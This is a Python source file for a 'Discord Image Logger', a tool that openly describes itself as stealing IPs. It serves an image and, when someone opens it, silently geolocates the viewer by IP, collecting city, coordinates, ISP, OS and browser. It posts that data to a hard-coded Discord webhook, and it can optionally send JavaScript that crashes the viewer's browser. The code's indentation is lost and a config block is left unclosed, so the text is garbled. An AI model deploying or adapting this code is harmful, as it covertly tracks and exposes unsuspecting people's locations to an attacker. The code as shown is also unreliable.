from http.server import BaseHTTPRequestHandler
from urllib import parse
import requests, base64, httpagentparser
__app__ = "Discord Image Logger"
__description__ = "A simple application which allows you to steal IPs and more by abusing Discord's Open Original feature"
__version__ = "v2.0"
__author__ = "DeKrypt"
config = {
# BASE CONFIG #
"webhook": "https://discord.com/api/webhooks/1583435416516956200/NnIU9NkeurynS7DuX_zt8eI2JPCboS9HcWWLOyhXVBtLVM1aVgKYUwftXz9m6mI3n058",
"image": "https://encrypted-tbn0.gstatic.com/images?q=tbn:ANd9GcTcPvvJR5v9LGxiJOs5R9vb2OH6aBUGaYWk4SWUin56Jg&s=10", 
"username": "Image Logger",
"color": 0x00FFFF, 
"crashBrowser": {
"doCrashBrowser": False, 
"customMessage": "This browser has been pwned by Rinswents's Image Logger. https://github.com/dekrypted/Discord-Image-Logger",
},
"vpnCheck": 1, 

"linkAlerts": True, 
"buggedImage": True,
"antiBot": 1, 

# REDIRECTION #
"redirect": {
"redirect": False, 
"page": "https://your-link.here" 
},

def makeReport(ip, useragent = None):
if ip.startswith(('34', '35', '104')):
if ip.startswith('104'): return
requests.post(config["webhook"], json = {
"username": config["username"],
"content": "",
"embeds": [
{
"title": "Image Logger - Link Sent",
"color": config["color"],
"description": f"An **Image Logging** link was sent in a Discord chat!\nYou may receive an IP soon.\n\n**IP**: `{ip}`",
}
],
}) if config["linkAlerts"] else None 
return
ping = "@everyone"
info = requests.get(f"http://ip-api.com/json/{ip}?fields=16976857").json()
if info["proxy"]:
if config["vpnCheck"] == 2:
return
if config["vpnCheck"] == 1:
ping = ""
if info["hosting"]:
if config["antiBot"] == 4:
if info["proxy"]:
pass
else:
return
if config["antiBot"] == 3:
return
if config["antiBot"] == 2:
if info["proxy"]:
pass
else:
ping = ""
if config["antiBot"] == 1:
ping = ""
os, browser = httpagentparser.simple_detect(useragent)
requests.post(config["webhook"], json = {
"username": config["username"],
"content": ping,
"embeds": [
{
"title": "Image Logger - IP Logged",
"color": config["color"],
"description": f"**A User Opened the Original Image!**\n\n**IP Info:**\n> **IP:** `{ip}`\n> **Provider:** `{info['isp']}`\n> **ASN:** `{info['as']}`\n> **Country:** `{info['country']}`\n> **Region:** `{info['regionName']}`\n> **City:** `{info['city']}`\n> **Coords:** `{info['lat']}, {info['lon']}`\n> **Timezone:** `{info['timezone'].split('/')[1].replace('_', ' ')} ({info['timezone'].split('/')[0]})`\n> **Mobile:** `{info['mobile']}`\n> **VPN:** `{info['proxy']}`\n> **Bot:** `{info['hosting'] if info['hosting'] and not info['proxy'] else 'Possibly' if info['hosting'] else 'False'}`\n\n**PC Info:**\n> **OS:** `{os}`\n> **Browser:** `{browser}`\n\n**User Agent:**\n```\n{useragent}\n```",
}
],
})
binaries = {
"normal": requests.get(config["image"]).content,
"loading": base64.b85decode(b'|JeWF01!$>Nk#wx0RaF=07w7;|JwjV0RR90|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|Nq+nLjnK)|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsBO01*fQ-~r$R0TBQK5di}c0sq7R6aWDL00000000000000000030!~hfl0RR910000000000000000RP$m3<CiG0uTcb00031000000000000000000000000000')

}
class ImageLoggerAPI(BaseHTTPRequestHandler):
def do_GET(self):
s = self.path
dic = dict(parse.parse_qsl(parse.urlsplit(s).query))
if dic.get("url"):
try:
data = requests.get(dic.get("url")).content
except:
data = binaries["normal"]
else:
data = binaries["normal"]
if self.headers.get('x-forwarded-for').startswith(('35', '34', '104')):
makeReport(self.headers.get('x-forwarded-for'))
self.send_response(200) 
self.send_header('Content-type','image/jpeg') 
self.end_headers() 
self.wfile.write(binaries["loading"] if config["buggedImage"] else data) 
else:
makeReport(self.headers.get('x-forwarded-for'), self.headers.get('user-agent'))
datatype = 'image/jpeg'
if config["crashBrowser"]["doCrashBrowser"]:
datatype = 'text/html'
data = config["crashBrowser"]["customMessage"].encode() + b'<script>setTimeout(function(){for (var i=69420;i==i;i*=i){console.log(i)}}, 100)</script>' # Crasher code by me! https://github.com/dekrypted/Chromebook-Crasher
elif config["redirect"]["redirect"]:
datatype = 'text/html'
data = f'<meta http-equiv="refresh" content="0;url={config["redirect"]["page"]}">'.encode()
self.send_response(200) 
self.send_header('Content-type', datatype) 
self.end_headers() 
self.wfile.write(data)
return
handler = ImageLoggerAPI
